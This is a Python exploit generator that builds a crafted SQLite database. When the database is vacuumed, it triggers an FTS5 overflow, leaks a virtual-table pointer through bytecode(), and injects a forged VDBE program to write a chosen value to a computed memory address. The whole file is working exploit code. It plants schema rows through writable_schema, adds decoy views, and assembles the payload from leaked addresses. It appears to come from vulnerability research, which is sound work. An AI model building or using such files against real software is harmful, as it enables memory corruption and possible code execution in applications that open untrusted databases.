#!/usr/bin/env python3
"""gen_dyn_fce5.py - dynamic VDBE-payload base for the fce5d43893 bin-1024
overflow, executed inside a VACUUM trigger (vtabs in vacuum_db).

Same structure as agents/dyn-payload/gen_dyn.py (which did it for the Fts5Data
header): pass 1 builds a table `ptxdyn` in vacuum_db whose payload page has
SQL-computed bytes (from the runtime `bytecode()` leak); pass 2 creates the
vtabs `tx`/`ty` in vacuum_db + a trigger on `go` that fills their shadow tables
and runs the join query `n CROSS JOIN ty('a*') y CROSS JOIN tx('c0 : a') x`.

The 901-byte payload is the one built by the placeholder source DB (gen_pw.py
with the static payload); the CTE replaces two 4-byte fields (op0.p3 and
op1.p3 of the 901-byte VdbeOp payload) dynamically:

  op0: OP_SetCookie P1=2 P2=301 P3=<bswap32(low32(&ft_vtab + OFF_TARGET) - 36)>
  op1: OP_SetCookie P1=2 P2=0   P3=<bswap32(MARKER)>
  op2: OP_Halt

i.e. pivot MemPage.aData (low 32 bits) onto the leaked Fts5FullTable + 0x40
(iSavepoint) and write MARKER there.

Usage: gen_dyn_fce5.py <src.db> <out.db> [--mode dyn|static] [--nrow 2]
                       [--target 64] [--marker 1234ABCD]
"""
import argparse, os, struct, sys
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_pw, mkprog

PAY_ID = (42 << 37) + 116   # tx_data row of the 901-byte payload page in gen_pw
BLK_OFF = 4                 # block = 4-byte BE size + 901-byte payload
UB_TARGET = 0x40            # iSavepoint field of Fts5FullTable (3.54: +0x40)
PROG_SLOT = 8               # trampoline: slots 0..7 = Goto(8), program starts at slot 8
P3_OFFS = [PROG_SLOT * 40 + 12, (PROG_SLOT + 1) * 40 + 12]   # payload offsets of op0.p3/op1.p3


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def build(src, out, mode='dyn', nrow=2, target=UB_TARGET, marker=0x1234ABCD, pagesize=1024, kind='write'):
    import sqlite3
    for f in (out,):
        if os.path.exists(f):
            os.remove(f)
    con = sqlite3.connect(out)
    con.execute("PRAGMA page_size=%d" % pagesize)
    con.execute("ATTACH '%s' AS s" % src)
    for (name, cols, suffix) in [
        ("p_tx_data", "id INTEGER PRIMARY KEY, block BLOB", ""),
        ("p_tx_idx", "segid, term, pgno, PRIMARY KEY(segid, term)", " WITHOUT ROWID"),
        ("p_tx_docsize", "id INTEGER PRIMARY KEY, sz BLOB", ""),
        ("p_tx_config", "k PRIMARY KEY, v", " WITHOUT ROWID"),
        ("p_tx_content", "id INTEGER PRIMARY KEY, c0, c1", ""),
        ("p_ty_data", "id INTEGER PRIMARY KEY, block BLOB", ""),
        ("p_ty_idx", "segid, term, pgno, PRIMARY KEY(segid, term)", " WITHOUT ROWID"),
        ("p_ty_docsize", "id INTEGER PRIMARY KEY, sz BLOB", ""),
        ("p_ty_config", "k PRIMARY KEY, v", " WITHOUT ROWID"),
    ]:
        tbl = name[2:]
        con.execute("CREATE TABLE %s(%s)%s" % (name, cols, suffix))
        con.execute("INSERT INTO %s SELECT * FROM s.%s" % (name, tbl))
    con.commit()
    con.execute("DETACH s")
    con.execute("CREATE VIRTUAL TABLE ft USING fts5(a)")
    con.execute("INSERT INTO ft(a) VALUES('hello world')")
    con.execute("CREATE TABLE n(x)")
    con.executemany("INSERT INTO n VALUES(?)", [(i,) for i in range(nrow)])
    con.execute("CREATE TABLE go(x)")
    con.execute("INSERT INTO go VALUES(1)")
    # decoy views (copy loop of VACUUM requires an object of the same name in main)
    for v in ["CREATE VIEW pwn AS SELECT 'decoy' AS z WHERE 0",
              "CREATE VIEW lp AS SELECT 'decoy' AS v WHERE 0",
              "CREATE VIEW ptxdyn AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0",
              "CREATE VIEW tx_data AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0",
              "CREATE VIEW tx_idx AS SELECT 1 AS segid, 2 AS term, 3 AS pgno WHERE 0",
              "CREATE VIEW tx_docsize AS SELECT 1 AS id, zeroblob(0) AS sz WHERE 0",
              "CREATE VIEW tx_config AS SELECT 1 AS k, 2 AS v WHERE 0",
              "CREATE VIEW tx_content AS SELECT 1 AS id, 2 AS c0, 3 AS c1 WHERE 0",
              "CREATE VIEW ty_data AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0",
              "CREATE VIEW ty_idx AS SELECT 1 AS segid, 2 AS term, 3 AS pgno WHERE 0",
              "CREATE VIEW ty_docsize AS SELECT 1 AS id, zeroblob(0) AS sz WHERE 0",
              "CREATE VIEW ty_config AS SELECT 1 AS k, 2 AS v WHERE 0"]:
        con.execute(v)
    con.commit()
    con.close()

    esc = lambda s: s.replace("'", "''")
    # --- pass 1: lp (leak text) and ptxdyn (dynamic payload page) -------------
    lp_sql = ("CREATE TABLE IF NOT EXISTS lp AS SELECT p4 AS v FROM "
              "bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'")
    if mode == 'dyn':
        dyn_expr = ("printf('%%08X', (((SELECT n FROM ptr) & 4294967295) + %d) & 4294967295)"
                    % (target - 36))          # low32(target_addr) - 36 = leak + target - 36
    else:
        dyn_expr = "'00000000'"
    mark_hex = "%08X" % (marker & 0xffffffff)
    if mode == 'dyn':
        # second operand also dynamic: marker ^ low32(leak)  (observed in NBFTSTAB_FREE)
        mark_expr = "printf('%%08X', ((((SELECT n FROM ptr) & 4294967295) + %d) & 4294967295))" % (marker & 0xffffffff)
    else:
        mark_expr = "'%s'" % mark_hex
    # block offsets: payload at block+4 ; p3 fields at block = 4 + P3_OFFS
    b0 = 4 + P3_OFFS[0]     # first 4-byte slot (block offset)
    b1 = 4 + P3_OFFS[1]
    ptxdyn_sql = (
        "CREATE TABLE IF NOT EXISTS ptxdyn AS WITH RECURSIVE "
        "leak(v) AS (SELECT p4 FROM bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'), "
        "hexs(s) AS (SELECT upper(substr(v,6)) FROM leak WHERE v LIKE 'vtab:%%'), "
        "c(i,n) AS (SELECT 1,0 UNION ALL SELECT i+1, n*16 + instr('0123456789ABCDEF', substr(hexs.s,i,1)) - 1 FROM c, hexs WHERE i <= length(hexs.s)), "
        "ptr(n) AS (SELECT n FROM c ORDER BY i DESC LIMIT 1) "
        "SELECT id, CASE WHEN id=%d THEN unhex(hex(substr(block,1,%d)) || %s || hex(substr(block,%d,%d)) || %s || hex(substr(block,%d))) ELSE block END AS block FROM p_tx_data"
        % (PAY_ID, b0, dyn_expr, b0 + 5, b1 - b0 - 4, mark_expr, b1 + 5))
    # --- pass 2: vtabs in vacuum_db + trigger ---------------------------------
    trig = ("CREATE TRIGGER tr AFTER INSERT ON go BEGIN "
            "INSERT INTO pwn SELECT 'leak:'||v FROM lp; "
            "DELETE FROM tx_data; INSERT INTO tx_data SELECT * FROM ptxdyn; "
            "DELETE FROM tx_idx; INSERT INTO tx_idx SELECT * FROM p_tx_idx; "
            "DELETE FROM tx_docsize; INSERT INTO tx_docsize SELECT * FROM p_tx_docsize; "
            "DELETE FROM tx_config; INSERT INTO tx_config SELECT * FROM p_tx_config; "
            "DELETE FROM tx_content; INSERT INTO tx_content SELECT * FROM p_tx_content; "
            "DELETE FROM ty_data; INSERT INTO ty_data SELECT * FROM p_ty_data; "
            "DELETE FROM ty_idx; INSERT INTO ty_idx SELECT * FROM p_ty_idx; "
            "DELETE FROM ty_docsize; INSERT INTO ty_docsize SELECT * FROM p_ty_docsize; "
            "DELETE FROM ty_config; INSERT INTO ty_config SELECT * FROM p_ty_config; "
            "INSERT INTO pwn SELECT count(*) FROM n CROSS JOIN ty('a*') AS y CROSS JOIN tx('c0 : a') AS x; "
            "END")
    con = sqlite3.connect(out)
    con.execute("PRAGMA writable_schema=ON")
    rows = [
        ('table', 'lp', 'lp', 3, lp_sql),
        ('table', 'ptxdyn', 'ptxdyn', 3, ptxdyn_sql),
        ('table', 'pwn', 'pwn', 3, 'CREATE TABLE IF NOT EXISTS pwn(z)'),
        ('index', 'txcreate', 'tx', 0, 'CREATE VIRTUAL TABLE tx USING fts5(c0, c1)'),
        ('index', 'tycreate', 'ty', 0, "CREATE VIRTUAL TABLE ty USING fts5(c0, content='')"),
        ('index', 'tr', 'go', 0, trig),
    ]
    for (typ, name, tbl, root, sql) in rows:
        con.execute("INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES(?,?,?,?,?)",
                    (typ, name, tbl, root, sql))
    con.commit()
    con.execute("PRAGMA writable_schema=RESET")
    con.commit()
    con.close()
    print("built", out, "mode=", mode, "nrow=", nrow)


def placeholder_payload(p2_aData=301, kind='write'):
    """kind='write': trampoline Goto(8) in slots 0..7, then
       SetCookie(2, 301, dyn), SetCookie(2, 0, dyn), Halt in slots 8..10.
       kind='halt' : trampoline, then Halt in slot 8 (sanity check).
    The two p3 fields are overwritten at runtime by the CTE (P3_OFFS)."""
    ops = [mkprog.op('Goto', p2=PROG_SLOT) for _ in range(PROG_SLOT)]
    if kind == 'halt':
        ops.append(mkprog.op('Halt'))
    else:
        ops.append(mkprog.op('SetCookie', p1=2, p2=p2_aData, p3=0))
        ops.append(mkprog.op('SetCookie', p1=2, p2=0, p3=0))
        if kind == 'write8':
            # second dword at target+4: P2=1, static value 0xDEADBEEF (bswap32)
            ops.append(mkprog.op('SetCookie', p1=2, p2=1,
                                 p3=int.from_bytes((0xDEADBEEF).to_bytes(4, 'big'), 'little')))
        ops.append(mkprog.op('Halt'))
    return mkprog.make_payload(ops)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('src')
    ap.add_argument('out')
    ap.add_argument('--mode', default='dyn', choices=['dyn', 'static'])
    ap.add_argument('--nrow', type=int, default=2)
    ap.add_argument('--target', type=lambda x: int(x, 0), default=UB_TARGET)
    ap.add_argument('--marker', type=lambda x: int(x, 0), default=0x1234ABCD)
    ap.add_argument('--kind', default='write', choices=['write', 'write8', 'halt'])
    a = ap.parse_args()
    build(a.src, a.out, a.mode, a.nrow, a.target, a.marker, kind=a.kind)


if __name__ == '__main__':
    main()
